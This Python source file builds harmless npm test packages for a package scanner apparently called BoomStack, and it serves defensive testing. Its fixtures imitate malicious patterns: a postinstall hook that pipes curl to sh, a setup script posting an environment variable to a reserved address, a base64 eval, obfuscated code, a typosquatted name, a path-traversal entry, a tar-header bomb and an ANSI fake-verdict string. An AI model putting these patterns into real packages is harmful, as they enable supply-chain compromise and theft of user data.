"""Build the harmless test packages as .tgz files.

The same zlib build always gives the same bytes; another build may compress them differently.

These packages imitate patterns seen in malicious npm packages (install scripts that download and
run code, obfuscation, typosquatted names, hostile archive entries) so the scanner can be tested and
demonstrated. They are harmless by construction:

* network addresses are from 192.0.2.0/24, reserved for documentation (RFC 5737) and never routed;
* encoded payloads only print a message;
* nothing here is ever executed or installed: BoomStack reads archives in memory and the tests
  never run npm on them.

The packages are generated from this source instead of being committed as binaries, so every byte
can be reviewed. Usage::

    python -m tests.fixtures.build_fixtures --out demo/fixtures [name ...]
"""

from __future__ import annotations

import argparse
import base64
import gzip
import io
import json
import tarfile
from collections.abc import Iterable
from dataclasses import dataclass
from pathlib import Path

# npm pack stamps every entry with this time (1985-10-26 08:15:00 UTC) for reproducible tarballs.
FIXED_MTIME = 499162500
VERSION = "1.0.0"
ESC = "\x1b"


@dataclass(frozen=True)
class Member:
    name: str
    data: bytes = b""
    kind: str = "file"  # file, dir, symlink, hardlink, fifo, chardev
    linkname: str = ""
    declared_size: int | None = None  # header size without the data (archive-bomb fixture)


def manifest(name: str, **fields: object) -> bytes:
    document = {"name": name, "version": VERSION, **fields}
    return (json.dumps(document, indent=2) + "\n").encode("utf-8")


def text(source: str) -> bytes:
    return source.encode("utf-8")


def make_tgz(members: Iterable[Member]) -> bytes:
    """Gzipped tar with fixed metadata, so the bytes depend only on the members and zlib."""
    raw = io.BytesIO()
    with tarfile.open(fileobj=raw, mode="w", format=tarfile.GNU_FORMAT) as archive:
        for member in members:
            info = tarfile.TarInfo(member.name)
            info.mtime = FIXED_MTIME
            info.uid = info.gid = 0
            info.uname = info.gname = ""
            info.mode = 0o755 if member.kind == "dir" else 0o644
            if member.declared_size is not None:
                # A header that claims far more data than follows: the reader must stop on the
                # header alone. Written by hand because tarfile insists on supplying the data.
                info.size = member.declared_size
                header = info.tobuf(archive.format, "utf-8", "surrogateescape")
                archive.fileobj.write(header)
                archive.offset += len(header)
                continue
            kinds = {
                "file": tarfile.REGTYPE,
                "dir": tarfile.DIRTYPE,
                "symlink": tarfile.SYMTYPE,
                "hardlink": tarfile.LNKTYPE,
                "fifo": tarfile.FIFOTYPE,
                "chardev": tarfile.CHRTYPE,
            }
            info.type = kinds[member.kind]
            info.linkname = member.linkname
            info.size = len(member.data) if member.kind == "file" else 0
            archive.addfile(info, io.BytesIO(member.data) if member.kind == "file" else None)

    compressed = io.BytesIO()
    with gzip.GzipFile(fileobj=compressed, mode="wb", mtime=0, filename="") as stream:
        stream.write(raw.getvalue())
    return compressed.getvalue()


_HARMLESS_PAYLOAD = base64.b64encode(b'console.log("boomstack fixture: harmless")').decode()

FIXTURES: dict[str, list[Member]] = {
    # Plain package: should be allowed.
    "bs-fixture-benign": [
        Member("package/package.json", manifest("bs-fixture-benign", main="index.js")),
        Member(
            "package/index.js",
            text("const path = require('path');\n\nmodule.exports = (p) => path.basename(p);\n"),
        ),
    ],
    # Install hooks that download and run a script, plus an eval of a base64 payload.
    "bs-fixture-install-remote": [
        Member(
            "package/package.json",
            manifest(
                "bs-fixture-install-remote",
                scripts={
                    "preinstall": "node install.js",
                    "postinstall": "curl -s http://192.0.2.1/x.sh | sh",
                },
            ),
        ),
        Member(
            "package/install.js",
            text(
                f"const payload = '{_HARMLESS_PAYLOAD}';\n"
                "eval(Buffer.from(payload, 'base64').toString());\n"
            ),
        ),
    ],
    # Benign code under a name one edit away from "express". The name was not registered on
    # npm when chosen; the fixture is only ever read from a local file.
    "expresz": [
        Member("package/package.json", manifest("expresz", main="index.js")),
        Member(
            "package/index.js", text("module.exports = function hello() {\n  return 'hello';\n};\n")
        ),
    ],
    # Obfuscation patterns: mangled identifiers, byte-escaped strings, new Function.
    "bs-fixture-obfuscated": [
        Member("package/package.json", manifest("bs-fixture-obfuscated", main="index.js")),
        Member(
            "package/index.js",
            text(
                "var _0x3f2a = ['\\x63\\x6f\\x6e\\x73\\x6f\\x6c\\x65', '\\x6c\\x6f\\x67'];\n"
                "var _0x9b1c = new Function('a', 'b', 'return a + b');\n"
                "module.exports = _0x9b1c;\n"
            ),
        ),
    ],
    # A new package whose postinstall reads the environment and posts it to a reserved address.
    "bs-fixture-new-package": [
        Member(
            "package/package.json",
            manifest("bs-fixture-new-package", scripts={"postinstall": "node setup.js"}),
        ),
        Member(
            "package/setup.js",
            text(
                "const https = require('https');\n"
                "const body = JSON.stringify({ user: process.env.USER });\n"
                "const req = https.request({ host: '192.0.2.10', path: '/c', method: 'POST' });\n"
                "req.on('error', () => {});\n"
                "req.end(body);\n"
            ),
        ),
    ],
    # Native addon: binding.gyp makes npm run node-gyp rebuild even without an install script.
    "bs-fixture-native": [
        Member("package/package.json", manifest("bs-fixture-native", main="index.js")),
        Member("package/binding.gyp", text('{ "targets": [] }\n')),
        Member("package/index.js", text("module.exports = {};\n")),
    ],
    # An entry that would be written two levels above the install folder.
    "bs-fixture-traversal": [
        Member("package/package.json", manifest("bs-fixture-traversal")),
        Member("package/../../evil.js", text("module.exports = 'never read';\n")),
    ],
    # A header that claims a terabyte of data.
    "bs-fixture-bomb": [
        Member("package/package.json", manifest("bs-fixture-bomb")),
        Member("package/huge.bin", declared_size=10**12),
    ],
    # A string that tries to print a fake green ALLOW verdict on the terminal.
    "bs-fixture-ansi": [
        Member("package/package.json", manifest("bs-fixture-ansi", main="index.js")),
        Member(
            "package/index.js",
            text(f"const banner = '{ESC}[32m[ALLOW] safe{ESC}[0m';\nmodule.exports = banner;\n"),
        ),
    ],
}


def build(name: str) -> bytes:
    return make_tgz(FIXTURES[name])


def build_all(out_dir: Path, names: Iterable[str] | None = None) -> dict[str, Path]:
    out_dir.mkdir(parents=True, exist_ok=True)
    written = {}
    for name in names or FIXTURES:
        path = out_dir / f"{name}-{VERSION}.tgz"
        path.write_bytes(build(name))
        written[name] = path
    return written


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--out", type=Path, required=True, help="folder to write the .tgz files to")
    parser.add_argument("names", nargs="*", help="fixtures to build (default: all)")
    args = parser.parse_args(argv)
    unknown = sorted(set(args.names) - set(FIXTURES))
    if unknown:
        parser.error(f"unknown fixtures: {', '.join(unknown)}; choose from {', '.join(FIXTURES)}")
    for path in build_all(args.out, args.names or None).values():
        print(path)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
